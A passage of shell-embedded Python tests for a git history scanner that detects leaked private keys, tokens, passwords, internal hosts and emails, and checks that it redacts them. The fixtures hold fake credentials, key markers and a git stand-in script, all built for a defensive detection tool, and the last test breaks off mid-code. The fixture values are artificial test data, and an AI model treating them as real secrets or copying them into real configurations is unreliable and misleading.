# 1.2 MB, in 1100 versions built here with fast-import: more than a gigabyte in all, which the scan
# must not hold at once. It reads a version only when one could hold a key, so it finishes, exit 0,
# with the marker line one hit; it reads only the versions that can hold a key, and its reader of
# whole files stops at the deadline the scan gives it
python3 -c "
import json, os, pathlib, shutil, stat, subprocess, sys, tempfile
script = os.path.abspath('plugins/atk/skills/security/scripts/history-scan.mjs')
nl, q, e = chr(10), chr(34), chr(61)
begin, end = '-----BEGIN RSA PRIV' + 'ATE KEY-----', '-----END RSA PRIV' + 'ATE KEY-----'
def writable(fn, path, _):
    os.chmod(path, stat.S_IWRITE); fn(path)
t = tempfile.mkdtemp(); r = os.path.join(t, 'repo')
try:
    subprocess.run(['git', 'init', '-q', r], check=True)
    base = ['var f%05d %s %s%s%s;' % (i, e, q, 'x' * 79, q) for i in range(12600)]
    base[0] = 'var marker ' + e + ' ' + q + begin + q + ';'
    p = subprocess.Popen(['git', '-C', r, 'fast-import', '--quiet'], stdin=subprocess.PIPE)
    for v in range(1100):
        lines = list(base); k = 1 + v % 12599
        lines[k] = 'var f%05d %s %sv%05d%s%s;' % (k, e, q, v, 'y' * 73, q)
        data = (nl.join(lines) + nl).encode()
        head = 'commit refs/heads/main' + nl + 'committer p <p@x> %d +0000' % (1700000000 + v) + nl + 'data 1' + nl + 'c' + nl
        p.stdin.write((head + 'M 100644 inline dist/bundle.js' + nl + 'data %d' % len(data) + nl).encode() + data + nl.encode())
    p.stdin.close(); assert p.wait() == 0, 'fast-import failed'
    subprocess.run(['git', '-C', r, 'symbolic-ref', 'HEAD', 'refs/heads/main'], check=True)
    # a block a later version completes with its END line, and one a later version makes by removing
    # a line that held both markers, each read although that version added no BEGIN line
    def g(*x): subprocess.run(['git', '-C', r, '-c', 'user.name' + e + 'p', '-c', 'user.email' + e + 'p@x', '-c', 'commit.gpgsign' + e + 'false'] + list(x), check=True, capture_output=True)
    def put(p, s): open(os.path.join(r, p), 'w', encoding='utf-8').write(s)
    body = ('ZZHALF' + 'H' * 58 + nl) * 3
    g('reset', '-q', '--hard'); put('half.js', begin + nl + body); put('mid.js', begin + nl + body + begin + ' ' + end + nl + end + nl); g('add', '-A'); g('commit', '-qm', 'k1')
    put('half.js', begin + nl + body + end + nl); put('mid.js', begin + nl + body + end + nl); g('commit', '-qam', 'k2')
    s = subprocess.run(['node', script], cwd=r, capture_output=True, text=True, encoding='utf-8')
    out = json.loads(s.stdout) if s.stdout else {}
    assert s.returncode == 0 and out.get('complete'), 'a large file naming the key marker in many versions stopped the scan: exit %s, %s' % (s.returncode, out.get('incomplete_reason'))
    got = sorted((h['path'], h['line'], h['at_head'], 'private key' in h['shape']) for h in out['hits'])
    want = [('dist/bundle.js', 1, 'present', True), ('half.js', 1, 'present', True), ('half.js', 1, 'present', True),
            ('mid.js', 1, 'present', True), ('mid.js', 1, 'present', True), ('mid.js', 5, 'removed', True)]
    assert got == want, 'hits %s, expected %s' % (got, want)
    k2 = subprocess.run(['git', '-C', r, 'rev-parse', 'HEAD'], capture_output=True, text=True, check=True).stdout.strip()
    assert sorted(h['path'] for h in out['hits'] if h['commit'] == k2) == ['half.js', 'mid.js'], 'a block made without a new BEGIN line was missed: %s' % out['hits']
    assert 'ZZHALF' not in s.stdout + s.stderr, 'a value reached the output'
    # the reader of whole files stops at the deadline, and reads whole otherwise
    lib = pathlib.Path('plugins/atk/skills/security/scripts/lib/git-history-stream.mjs').resolve().as_uri()
    a = chr(39); js = os.path.join(t, 'reader.mjs')
    open(js, 'w').write(nl.join(['import { blobReader } from ' + a + lib + a + ';', 'const say = (x) => console.log(x);',
        'const late = blobReader(process.argv[2], Date.now() - 1);', 'await late.read(' + a + 'HEAD:dist/bundle.js' + a + ').then(() => say(' + a + 'read' + a + '), (x) => say(x.message));',
        'const r = blobReader(process.argv[2], Infinity);', 'say((await r.read(' + a + 'HEAD:dist/bundle.js' + a + ')).length);', 'say(await r.read(' + a + 'HEAD:nothing' + a + '));', 'r.end();']))
    s = subprocess.run(['node', js, r], capture_output=True, text=True, encoding='utf-8')
    said = s.stdout.splitlines()
    assert s.returncode == 0 and said[0:1] == ['time limit'] and int(said[1]) > 1000000 and said[2] == 'null', 'the reader of whole files: %s %s' % (said, s.stderr[-300:])
    # which versions are read: one that adds a marker line, and one whose version before held a block
    kv = pathlib.Path('plugins/atk/skills/security/scripts/lib/private-key-versions.mjs').resolve().as_uri()
    vs = [dict(blob=b, old=o, path='p', commit='c', touched=t1) for b, o, t1 in (('a', '0', True), ('b', 'a', False), ('c', 'b', False), ('x', 'c', True), ('y', 'x', False), ('z', 'y', False))]
    open(js, 'w').write(nl.join(['import { readKeyVersions } from ' + a + kv + a + ';', 'const reads = []; const blk = ' + json.dumps(begin + nl + 'b' + nl + end) + ';',
        'await readKeyVersions(' + json.dumps(vs) + ', async (b) => { reads.push(b); return b ' + e * 3 + ' ' + a + 'x' + a + ' ? blk : ' + a + 'plain' + a + '; }, () => {});', 'console.log(reads.join(' + a + ',' + a + '));']))
    s = subprocess.run(['node', js], capture_output=True, text=True, encoding='utf-8')
    assert s.returncode == 0 and s.stdout.strip() == 'a,x,y', 'versions read: %s %s' % (s.stdout.strip(), s.stderr[-300:])
    # the scan gives its reader of whole files the deadline: a git whose cat-file --batch is slow to
    # start stops the key read at --max-seconds. A shell script stands in for git, so not on Windows
    shim = os.name != 'nt'
    if shim:
        d, bindir, k = chr(36), os.path.join(t, 'bin'), os.path.join(t, 'k'); os.makedirs(bindir)
        open(os.path.join(bindir, 'git'), 'w').write('#!/bin/sh' + nl + 'for x in ' + q + d + '@' + q + '; do [ ' + q + d + 'x' + q + ' ' + e + ' --batch ] && sleep 4; done' + nl + 'exec ' + q + shutil.which('git') + q + ' ' + q + d + '@' + q + nl)
        os.chmod(os.path.join(bindir, 'git'), 0o755)
        r = k; subprocess.run(['git', 'init', '-q', k], check=True); put('key.js', begin + nl + body + end + nl); g('add', '-A'); g('commit', '-qm', 'k')
        s = subprocess.run(['node', script, '--max-seconds', '2'], cwd=k, capture_output=True, text=True, encoding='utf-8', env=dict(os.environ, PATH=bindir + os.pathsep + os.environ['PATH']))
        out = json.loads(s.stdout) if s.stdout else {}
        assert s.returncode == 3 and out.get('incomplete_reason') == 'time limit of 2 seconds reached', 'the key read did not stop at --max-seconds: exit %s, %s' % (s.returncode, out.get('incomplete_reason'))
finally:
    shutil.rmtree(t, **({'onexc': writable} if sys.version_info >= (3, 12) else {'onerror': writable}))
print('OK security history scan reads a large file naming the key marker in 1100 versions and finishes, reads only the versions that can hold a key' + (', stops its key read at --max-seconds' if shim else '; the --max-seconds check needs a POSIX shell and was not run'))"

# atk:security's history scan under --identities, on a history built here, every email and host
# assembled from parts: an author and a tagger in a confirmed domain are hits, one in a domain that
# only ends with the same letters is not; in content, an email and a host of the confirmed domain,
# the private ranges with their edges (172.15 and 172.32 are not private, 172.16 and 172.31 are),
# fc00::/7, a loopback name other than localhost, and the four suffixes where they stand as a host,
# not as a property in code; localhost, 127.0.0.1 and public addresses are not hits; a host in an
# environment file is never read. A commit message trailer and a tag message are read; a login in a
# URL is taken out, its password nowhere, and an scp address is a host, not an email; a suffix host
# in XML, a directive and a list is a host, and a Python import or an indented assignment is not; a
# host on a line edited later is still present at HEAD; a non-ASCII local part hides nothing; a path
# that is itself a host is a hit and is printed redacted, in its own hit and in every other. Standard
# output and standard error hold no local part, no full host and no value, only the redacted forms;
# the --detail file holds them, and is written only where git ignores it. --domains folds each domain
# to what a company registers and prints a machine name, a name with no dot and an address with no
# domain by their class only, and names the remote's without its login; a graft file or
# GIT_GRAFT_FILE cutting history off changes nothing; a wrong argument exits 2. The developer's own
# git configuration is kept out, so a global exclude cannot hide what the fixture commits
python3 -c "
import json, os, shutil, stat, subprocess, sys, tempfile
script = os.path.abspath('plugins/atk/skills/security/scripts/history-scan.mjs')
nl, e = chr(10), chr(61)
dom = 'zzcorp' + '.com'; evil = 'evil-' + dom
la, lb, lc, lt, lm, lj = 'zzalice' + 'local', 'zzbob' + 'local', 'zzcarol' + 'local', 'zztagger' + 'local', 'zzmallory' + 'local', 'jos' + chr(233) + 'zz'
host = 'db1.' + dom; envhost = 'db9.' + dom; lan, svc, mac, lo = 'build01' + '.lan', 'svc' + '.internal', 'mac' + '.local', 'app' + '.localhost'
xml, ngx, pa, pb, msgh = 'db2' + '.lan', 'backend' + '.internal', 'a' + '.internal', 'b' + '.internal', 'build7' + '.lan'
gitlab, db3, pathhost, machine = 'gitlab.' + dom, 'db3.' + dom, 'db01.' + dom, 'zzbox-mbp' + '.local'
urlip, tagip, peerip = '10.9' + '.8.7', '10.4' + '.4.4', '10.5' + '.5.5'
pwv, secretv = 'ZZURL' + 'PW42', 'ZZDBPASS' + 'WORD7'
priv = ['10.1' + '.2.3', '172.16' + '.0.9', '172.31' + '.255.1', '192.168' + '.1.1', 'fd12:3456' + '::1']
public = ['172.15' + '.0.1', '172.32' + '.0.1', '8.8' + '.8.8', '127.0' + '.0.1', 'fe80' + '::1', 'api.' + evil]
full = [la, lb, lc, lt, lm, lj, host, envhost, lan, svc, mac, lo, 'ip6-' + 'localhost', 'usr' + 'zz', 'pw' + 'zz9', xml, ngx, pa, pb, msgh, gitlab, db3, pathhost,
        machine, urlip, tagip, peerip, pwv, secretv, 'ci.' + dom, 'nodomain' + 'zz'] + priv
ssh3, env4, li5, d6, d7, msg2 = 'deploy3' + '.corp', 'db4' + '.internal', 'db5' + '.lan', 'db6.' + dom, 'db7.' + dom, 'build8' + '.lan'
oldip, dumpip, sufip, refip, idip = '10.8' + '.8.8', '10.6' + '.6.6', '10.3' + '.3.3', '10.7' + '.7.7', '10.2' + '.2.2'
pwat, pwv2, msgsecret = 'pa' + '@ss', 'ZZDSN' + 'PW43', 'ghp' + '_ZZMSGSECRET123'
keyuser, d2, d4, sufdir, mbox = 'zzkey' + 'user', 'db02.' + dom, 'db04.' + dom, 'build02' + '.lan', 'zzbox2' + '.localdomain'
full += [ssh3, env4, li5, d6, d7, msg2, oldip, dumpip, sufip, refip, idip, pwv2, msgsecret, keyuser, d2, d4, sufdir, mbox, 'ss@']
base_env = dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM='1')
def writable(fn, path, _):
    os.chmod(path, stat.S_IWRITE); fn(path)
t = tempfile.mkdtemp(); r = os.path.join(t, 'repo'); os.makedirs(r)
def g(*x, env=None):
    return subprocess.run(['git', '-C', r] + list(x), check=True, capture_output=True, text=True, encoding='utf-8', env=env or base_env).stdout
def put(p, s):
    os.makedirs(os.path.dirname(os.path.join(r, p)) or r, exist_ok=True); open(os.path.join(r, p), 'w', encoding='utf-8').write(s)
def scan(*args, env=None, cwd=None):
    p = subprocess.run(['node', script] + list(args), capture_output=True, text=True, encoding='utf-8', cwd=cwd or r, env=env or base_env)
    return p, (json.loads(p.stdout) if p.stdout else None)
def who(name, mail):
    return dict(base_env, GIT_AUTHOR_NAME=name, GIT_AUTHOR_EMAIL=mail, GIT_COMMITTER_NAME='p', GIT_COMMITTER_EMAIL='p@x')
try:
    g('init', '-q'); g('config', 'user.email', 'p@x'); g('config', 'user.name', 'p'); g('config', 'commit.gpgsign', 'false'); g('config', 'tag.gpgsign', 'false')
    lines = ['db: ' + host, 'contact: ' + lc + '@' + dom, 'lan: ' + lan, 'svc: http://' + svc + ':8080/x', 'mac: ' + chr(34) + mac + chr(34), 'lo: ' + lo,
             'six: ip6-' + 'localhost', 'loop: localhost', 'url: postgres://app:' + pwv + '@' + urlip + '/db', 'git: git@' + gitlab + ':team/r.git',
             'xml: <host>' + xml + '</host>', 'nginx: server ' + ngx + ':8080;', 'proxy: NO_PROXY' + e + pa + ',' + pb, 'uni: ' + lj + '@' + dom,
             'DB_PASS' + 'WORD' + e + secretv + ' # ' + db3, 'cmd: ssh ' + ssh3 + ' -p 22', 'env: DB_HOST' + e + env4 + ' DB_PORT' + e + '5432', '  - ' + li5,
             'url2: https://u:' + pwat + '@' + d6 + '/x', 'dsn: app:' + pwv2 + '@' + d7 + ':5432/x', 'old: ' + oldip]
    lines += ['p%d: %s' % (i, x) for i, x in enumerate(priv)] + ['q%d: %s' % (i, x) for i, x in enumerate(public)]
    put('config.yml', nl.join(lines) + nl)
    put('app.js', 'const x ' + e + ' obj.local;' + nl + 'if (cfg.internal) {}' + nl + 'from settings.local import *' + nl + '    self.local ' + e + ' x' + nl
        + 'import settings.local' + nl + 'return obj.local;' + nl)
    put('host_vars/' + pathhost + '.yml', 'peer: ' + peerip + nl)
    put('keys/' + keyuser + '@' + dom + '.pub', 'ssh-ed25519 AAAA' + nl); put('backup/' + d2 + '.tar.gz', 'x' + nl)
    put('dumps/' + dumpip + '-dump.txt', 'x' + nl); put('deploy/' + sufdir + '/run.sh', 'peer: ' + sufip + nl)
    put('.env', 'DB_HOST' + e + envhost + nl); g('add', '-A'); g('commit', '-qm', '1', env=who('a', la + '@' + dom))
    put('b.txt', 'b' + nl); g('add', '-A')
    g('commit', '-qm', '2' + nl + nl + 'deployed to http://' + msgh + '/' + nl + nl + 'Co-authored-by: M <' + lm + '@' + dom + '>', env=who('b', lb + '@' + evil))
    put('m.txt', 'm' + nl); g('add', '-A')
    g('commit', '-qm', 'm' + nl + nl + '#commit zz' + nl + 'see http://' + msg2 + '/' + nl + 'token ' + msgsecret, env=who('c', 'zzbox@' + machine))
    put('n.txt', 'n' + nl); g('add', '-A'); g('commit', '-qm', 'n', env=who('d', 'nodomain' + 'zz'))
    put('o.txt', 'o' + nl); g('add', '-A'); g('commit', '-qm', 'o', env=who('e', 'zzu@[' + idip + ']'))
    put('q.txt', 'q' + nl); g('add', '-A'); g('commit', '-qm', 'q', env=who('f', 'zzu2@' + mbox))
    edited = [('db: ' + host + ':5433' if x.startswith('db: ') else 'old: 1' + oldip + '0' if x.startswith('old: ') else x) for x in lines if lan not in x]
    put('config.yml', nl.join(edited) + nl); g('commit', '-qam', '3')
    g('-c', 'user.email' + e + lt + '@ci.' + dom, 'tag', '-a', 'v1', '-m', 'v1 on ' + tagip)
    g('branch', 'fix-' + d4 + '-timeout'); g('branch', 'hotfix/' + refip)
    g('remote', 'add', 'origin', 'https://' + 'usr' + 'zz:' + 'pw' + 'zz9@git.' + dom + '/t/r.git')
    d = os.path.join(r, 'docs', 'derived', 'security', 'delivery'); os.makedirs(d); put('docs/derived/security/delivery/.gitignore', '*' + nl)
    det = 'docs/derived/security/delivery/run-detail.tsv'
    p, out = scan('--identities', '--internal', dom, '--detail', det)
    assert p.returncode == 0 and out['complete'], 'the identities scan did not finish: %s %s' % (p.returncode, p.stderr)
    got = sorted((h['kind'], h['class'], h['shown'], h['shape'], h['path'] or '', h['at_head'] or '') for h in out['hits'] if h['kind'] in ('email', 'host'))
    R, P = '<redacted: email>@', '<redacted: host>'
    hp = 'host_vars/' + P + '.' + dom + '.yml'
    def c(kind, cls, shown, n=1, path='config.yml', at='present', shape='content'):
        return [(kind, cls, shown, shape, path, at)] * n
    want = sorted(c('email', 'confirmed domain', R + dom, shape='author', path='', at='') + c('email', 'confirmed domain', R + P + '.' + dom, shape='tagger', path='', at='')
                  + c('email', 'internal suffix', R + P, shape='author', path='', at='') + c('email', 'confirmed domain', R + dom, shape='message', path='', at='')
                  + c('host', 'internal suffix', P, shape='message', path='', at='') + c('host', 'private address', P, shape='tag message', path='', at='')
                  + c('email', 'confirmed domain', R + dom, 2) + c('host', 'confirmed domain', P + '.' + dom, 3)
                  + c('host', 'internal suffix', P, at='removed') + c('host', 'internal suffix', P, 6) + c('host', 'loopback name', P, 2)
                  + c('host', 'private address', P, len(priv) + 1) + c('host', 'confirmed domain', P + '.' + dom, path=hp, shape='path')
                  + c('host', 'private address', P, path=hp))
    hr = lambda n: 'refs/heads/' + n
    want = sorted(want + c('email', 'private address', R + P, shape='author', path='', at='') + c('host', 'internal suffix', P, shape='message', path='', at='')
                  + c('host', 'internal suffix', P, 3) + c('host', 'confirmed domain', P + '.' + dom, 2) + c('host', 'private address', P, at='removed')
                  + c('email', 'confirmed domain', R + dom, path='keys/' + R + dom + '.pub', shape='path')
                  + c('host', 'confirmed domain', P + '.' + dom, path='backup/' + P + '.' + dom + '.tar.gz', shape='path')
                  + c('host', 'private address', P, path='dumps/' + P + '-dump.txt', shape='path') + c('host', 'private address', P, path='deploy/' + P + '/run.sh')
                  + c('host', 'confirmed domain', P + '.' + dom, path=hr(P + '.' + dom + '-timeout'), shape='ref', at='')
                  + c('host', 'private address', P, path=hr('hotfix/' + P), shape='ref', at=''))
    assert got == want, 'identity hits %s, expected %s' % (got, want)
    assert all(h['commit'] is None or (len(h['commit']) == 40 and set(h['commit']) <= set('0123456789abcdef')) for h in out['hits']), 'a message line set a commit field'
    assert any(h['kind'] == 'secret' and h['path'] is None for h in out['hits']), 'a secret in a commit message was not found'
    assert hr(P + '.' + dom + '-timeout') in out['scanned']['refs'] and hr('hotfix/' + P) in out['scanned']['refs'], 'a ref naming a host was printed whole: %s' % out['scanned']['refs']
    assert not any(h['path'] in ('.env', 'app.js') for h in out['hits'] if h['kind'] in ('email', 'host')), 'an environment file was read, or code was taken for a host'
    assert any(h['kind'] == 'credential-file' and h['path'] == '.env' for h in out['hits']), 'the environment file was never committed, so nothing was tested'
    assert out['detail']['count'] == len(want) and out['detail']['path'] == det, 'detail: %s' % out['detail']
    text = (p.stdout + p.stderr).lower()
    leaked = [x for x in full + public if x.lower() in text]
    assert not leaked, 'a local part, a value or a full host reached the output: %d of them' % len(leaked)
    tsv = open(os.path.join(r, det), encoding='utf-8').read()
    assert all(x in tsv for x in (la + '@' + dom, lt + '@ci.' + dom, lm + '@' + dom, lj + '@' + dom, host, lan, svc, mac, lo, msgh, tagip, gitlab, urlip, 'host_vars/' + pathhost + '.yml') + tuple(priv)), 'the detail file is not what was found'
    assert envhost not in tsv and lb not in tsv and pwv not in tsv and secretv not in tsv, 'the detail file holds what was never to be read or written'
    assert all(x in tsv for x in ('keys/' + keyuser + '@' + dom + '.pub', 'fix-' + d4 + '-timeout', d6, d7, oldip)) and not any(x in tsv for x in ('ss@', pwv2, msgsecret)), 'the detail file is not what was found, or holds a password'
    # a graft file, then GIT_GRAFT_FILE, cutting the history off at HEAD changes nothing
    head = g('rev-parse', 'HEAD').strip(); base = [(h['kind'], h['path'], h['commit']) for h in out['hits']]
    os.makedirs(os.path.join(r, '.git', 'info'), exist_ok=True); open(os.path.join(r, '.git', 'info', 'grafts'), 'w', encoding='utf-8').write(head + nl)
    p2, o2 = scan('--identities', '--internal', dom)
    os.remove(os.path.join(r, '.git', 'info', 'grafts')); gf = os.path.join(t, 'grafts'); open(gf, 'w', encoding='utf-8').write(head + nl)
    p3, o3 = scan('--identities', '--internal', dom, env=dict(base_env, GIT_GRAFT_FILE=gf))
    for pp, oo in ((p2, o2), (p3, o3)):
        assert pp.returncode == 0 and [(h['kind'], h['path'], h['commit']) for h in oo['hits']] == base and oo['scanned']['commits'] == out['scanned']['commits'], 'a graft cut the history: %s' % oo['scanned']
    p, out = scan('--domains')
    ds = {x['domain']: x['count'] for x in out['domains']['identities']}
    want_ds = {dom: 2, evil: 1, P + ' (internal suffix)': 1, P + ' (no dot)': 1, '<redacted: address with no domain>': 1, P + ' (address)': 1, P + ' (machine name)': 1}
    assert p.returncode == 0 and ds == want_ds and out['domains']['remotes'] == [dom] and not out['hits'] and out['not_scanned'], 'domains: %s' % out.get('domains')
    assert not any(x.lower() in (p.stdout + p.stderr).lower() for x in full), 'a local part, a login or a full host reached the --domains output'
    for args in (['--detail', 'loose.tsv', '--identities'], ['--identities', '--detail', det], ['--identities', '--detail', '../out.tsv'], ['--identities', '--detail', 'no/such/dir/x.tsv'],
                 ['--internal', dom], ['--identities', '--internal', 'a..' + dom], ['--identities', '--internal'], ['--domains', '--identities'], ['--detail', det]):
        pp, _ = scan(*args)
        assert pp.returncode == 2 and not pp.stdout and pp.stderr.startswith('history-scan: '), 'not refused with exit 2: %s %s' % (args, pp.stderr)
    assert not os.path.exists(os.path.join(r, 'loose.tsv')), 'a detail file git would track was written'
finally:
    shutil.rmtree(t, **({'onexc': writable} if sys.version_info >= (3, 12) else {'onerror': writable}))
print('OK security history scan under --identities, %d email and host hits, the private ranges at their edges, no local part or full host in the output, the detail file only where git ignores it, grafts change nothing' % len(want))"

# atk:security's history scan on the inputs the closing review of #210 named, on a history built here
# with every email, host and value assembled from parts: a lone carriage return in a commit message,
# before a line that looks like the walk's header and before a private address, and as a file's line
# end; a secret at a path named for a host, which the detail file keeps a row for; a host and an email
# put in single quotes at HEAD, still present; a secret in a tag message, said to come from the tag,
# and one in a commit message; a password holding a slash, a question mark, a hash or an @, none of
# it read as an address; minified JSON; sip: and email: addresses; a path segment starting with a dot;
# a property after a control word or a receiver, not a host; a host repeated in one path in two cases,
# and two hosts in one path; an annotated tag with no tagger; a two-label machine name and a ref
# naming one under --domains, and a push URL; an unborn HEAD with refs, and a HEAD that cannot be
# listed, neither compared. Every failure is collected and named, and no local part, full host or
# value reaches either stream of any run. A bare label looked for in the output holds a letter that is
# no hex digit, or the hash of a commit made at run time could hold it by chance
python3 -c "
import json, os, shutil, stat, subprocess, sys, tempfile
script = os.path.abspath('plugins/atk/skills/security/scripts/history-scan.mjs')
nl, e, q, cr, dq = chr(10), chr(61), chr(39), chr(13), chr(34)
dom = 'zzcorp' + '.com'; R, P = '<redacted: email>@', '<redacted: host>'
crhost, crip, cfip, dotip, tagip = 'db11.' + dom, '10.11' + '.1.1', '10.12' + '.2.2', '10.14' + '.4.4', '10.13' + '.3.3'
crsec, tagsec, msgsec, pathsec = 'ghp' + '_ZZCRSEC1', 'ghp' + '_ZZTAGSEC2', 'ghp' + '_ZZMSGSEC3', 'ghp' + '_ZZPATHSEC4'
sufdir, qhost, qlocal, taghost = 'build03' + '.lan', 'db12.' + dom, 'zzquote' + 'local', 'rel-dz13.' + dom
dothost, dotsuf, mach, machlocal, nas = 'db14.' + dom, 'build04' + '.lan', 'build01' + '.lab', 'zzci' + 'local', 'nas' + '.home'
pw = ['db2%d.' % i + dom for i in range(1, 6)]; urluser, urlpw, dcname, envlocal = 'zzurl' + 'local', 'zzurl' + 'pw5', 'build05' + '.dc', '.env' + '.local'; siplocal, emlocal, jlocal, jhost = 'zzsip' + 'local', 'zzem' + 'local', 'zzjson' + 'local', 'x1.' + dom
b6a, b6b = 'dz05.' + dom, 'dz06.' + dom; pushdom = 'zzpush' + '.org'; afterip = '10.15' + '.5.5'; envhostname = 'db07' + '.lan'
pemhost, keyhost, envmode = 'db08' + '.lan', 'build06' + '.corp', '.env.production' + '.local'
full = [crhost, crip, cfip, dotip, tagip, afterip, crsec, tagsec, msgsec, pathsec, sufdir, qhost, qlocal, 'dz13', dothost, dotsuf, mach, machlocal,
        siplocal, emlocal, jlocal, jhost, 'dz05', 'dz06', 'cd@', 'ss@', urluser, urlpw, dcname, envhostname, pemhost, keyhost] + pw
base_env = dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM='1')
def writable(fn, path, _):
    os.chmod(path, stat.S_IWRITE); fn(path)
t = tempfile.mkdtemp(); r = os.path.join(t, 'repo'); os.makedirs(r)
def g(*x, env=None):
    return subprocess.run(['git', '-C', r] + list(x), check=True, capture_output=True, text=True, encoding='utf-8', env=env or base_env).stdout
def put(p, s):
    os.makedirs(os.path.dirname(os.path.join(r, p)) or r, exist_ok=True); open(os.path.join(r, p), 'w', encoding='utf-8', newline='').write(s)
def scan(*args):
    p = subprocess.run(['node', script] + list(args), capture_output=True, text=True, encoding='utf-8', cwd=r, env=base_env)
    return p, (json.loads(p.stdout) if p.stdout else None)
def who(mail):
    return dict(base_env, GIT_AUTHOR_NAME='a', GIT_AUTHOR_EMAIL=mail, GIT_COMMITTER_NAME='p', GIT_COMMITTER_EMAIL='p@x')
bad = []
def check(ok, label):
    if not ok: bad.append(label)
def clean(p, extra=()):
    text = (p.stdout + p.stderr).lower(); return not [x for x in full + list(extra) if x.lower() in text]
try:
    g('init', '-q'); g('config', 'user.email', 'p@x'); g('config', 'user.name', 'p'); g('config', 'commit.gpgsign', 'false'); g('config', 'tag.gpgsign', 'false')
    put('cr.txt', 'a' + cr + 'token ' + crsec + cr + 'peer: ' + cfip + nl)
    put('deploy/' + sufdir + '/run.sh', 'token ' + pathsec + nl)
    put('q.yml', 'host: ' + qhost + nl + 'mail: ' + qlocal + '@' + dom + nl)
    put('app.py', 'if self.local:' + nl + '    x ' + e + ' obj.local' + nl + 'while node.local:' + nl + 'assert x.lan' + nl)
    put('min.json', '{' + dq + 'homepage' + dq + ':' + dq + 'https://' + jhost + dq + ',' + dq + 'author' + dq + ':' + dq + jlocal + '@' + dom + dq + '}' + nl)
    pg = 'postgres://' + 'app:'
    put('pw.txt', 'a: ' + pg + 'ab/cd@' + pw[0] + '/x' + nl + 'b: ' + pg + 'ab?cd@' + pw[1] + '/x' + nl
        + 'c: ' + pg + 'ab#cd@' + pw[2] + '/x' + nl + 'd: app:p@ss@' + pw[3] + ':5432/x' + nl
        + 'e: https://' + urluser + '@' + dom + ':' + urlpw + '@' + pw[4] + '/r.git' + nl)
    put(envlocal, 'X' + e + '1' + nl); put('.env.' + envhostname, 'X' + e + '1' + nl); put(envmode, 'X' + e + '1' + nl)
    put('.' + pemhost + '.pem', 'x' + nl); put('certs/.' + keyhost + '.key', 'x' + nl)
    put('addr.txt', 'sip:' + siplocal + '@' + dom + nl + 'email:' + emlocal + '@' + dom + nl)
    put('cfg/.' + dothost + '/a.txt', 'a' + nl); put('cfg/.' + dotsuf + '.yml', 'peer: ' + dotip + nl)
    b6 = 'b6/' + b6a.upper() + '/b-' + b6b + '/' + b6a + '.txt'; put(b6, 'a' + nl)
    g('add', '-A'); g('commit', '-qm', '1', env=who('p@x'))
    put('q.yml', 'host: ' + q + qhost + q + nl + 'mail: ' + q + qlocal + '@' + dom + q + nl); g('add', '-A')
    g('commit', '-q', '--cleanup' + e + 'verbatim', '-m', 'fix' + cr + '#commit ' + crhost + nl + 'x' + cr + crip + nl + 'peer ' + afterip + nl, env=who('p@x'))
    put('m.txt', 'm' + nl); g('add', '-A'); g('commit', '-qm', 'm' + nl + nl + 'token ' + msgsec, env=who(machlocal + '@' + mach))
    put('m2.txt', 'm' + nl); g('add', '-A'); g('commit', '-qm', 'm2', env=who(machlocal + '@' + dcname))
    g('tag', '-a', taghost, '-m', 'release token ' + tagsec)
    head = g('rev-parse', 'HEAD').strip()
    # bytes, so Windows does not turn each newline into two characters; --no-strict, since git refuses
    # a tag with no tagger unless told to take it
    tag = subprocess.run(['git', '-C', r, 'mktag', '--no-strict'], input=('object ' + head + nl + 'type commit' + nl + 'tag notagger' + nl + nl + 'note on ' + tagip + nl).encode('utf-8'),
                         capture_output=True, check=True, env=base_env).stdout.decode('utf-8').strip()
    g('update-ref', 'refs/tags/notagger', tag); g('branch', 'fix/' + nas)
    g('remote', 'add', 'origin', 'https://git.' + dom + '/t/r.git'); g('config', 'remote.origin.pushurl', 'https://git.' + pushdom + '/t/r.git')
    os.makedirs(os.path.join(r, 'docs', 'derived', 'security', 'delivery')); put('docs/derived/security/delivery/.gitignore', '*' + nl)
    det = 'docs/derived/security/delivery/run-detail.tsv'
    p, out = scan('--identities', '--internal', dom, '--detail', det)
    check(p.returncode == 0 and out and out['complete'], 'the identities scan did not finish')
    hits = out['hits'] if out else []
    at = lambda path: [h for h in hits if h['path'] == path]
    check(all(h['commit'] is None or (len(h['commit']) == 40 and set(h['commit']) <= set('0123456789abcdef')) for h in hits), 'S31 a message line set a commit field')
    check(len([h for h in hits if h['kind'] == 'host' and h['class'] == 'private address' and h['shape'] == 'message']) == 2, 'S31 a private address after a carriage return in a message was missed')
    check(any(h['kind'] == 'host' and h['class'] == 'confirmed domain' and h['shape'] == 'message' for h in hits), 'S31 a host after a carriage return in a message was missed')
    check(any(h['kind'] == 'secret' for h in at('cr.txt')) and any(h['kind'] == 'host' for h in at('cr.txt')), 'S31 what follows a carriage return in a file was dropped')
    raw = open(os.path.join(r, det), encoding='utf-8').read() if os.path.exists(os.path.join(r, det)) else ''
    rows = [x.split(chr(9)) for x in raw.split(nl)[1:-1]]
    check(any(x[0] == 'secret' and x[5] == 'deploy/' + sufdir + '/run.sh' and x[3] == '' for x in rows), 'S25 no detail row for a secret at a path naming a host')
    check(out and out.get('detail', {}).get('count') == len(rows), 'S25 the detail count is not the rows it holds')
    check(at('deploy/' + P + '/run.sh') and all(h['kind'] == 'secret' for h in at('deploy/' + P + '/run.sh')), 'S25 the secret path was not printed redacted')
    check(at('q.yml') and all(h['at_head'] == 'present' for h in at('q.yml')), 'S33 a value in single quotes at HEAD read as removed')
    froms = [h.get('from') for h in hits if h['kind'] == 'secret' and h['path'] is None]
    check('message' in froms, 'S32 a secret in a commit message is not said to come from the message')
    check(any((f or '').startswith('tag message refs/tags/') and 'dz13' not in f for f in froms), 'S32 a secret in a tag message is not said to come from the tag, redacted')
    notagger = [h for h in hits if h['kind'] == 'host' and h['class'] == 'private address' and h['shape'] == 'tag message']
    check(notagger, 'S23 the message of a tag with no tagger was not read')
    check(notagger and notagger[0].get('from') == 'tag message refs/tags/notagger', 'S32 a host in a tag message is not said to come from the tag')
    check(not [h for h in at('pw.txt') if h['kind'] == 'email'] and len([h for h in at('pw.txt') if h['kind'] == 'host']) == 5, 'S20 or S38 a password fragment read as an address, or a host missed')
    check(any(h['kind'] == 'credential-file' and h['path'] == envlocal for h in hits), 'S37 a credential file named for a suffix was printed as a host')
    check(any(h['kind'] == 'credential-file' and h['path'] == '.env.' + P for h in hits), 'S39 a credential file named for a machine printed the machine, or lost its stem')
    creds = [h['path'] for h in hits if h['kind'] == 'credential-file']
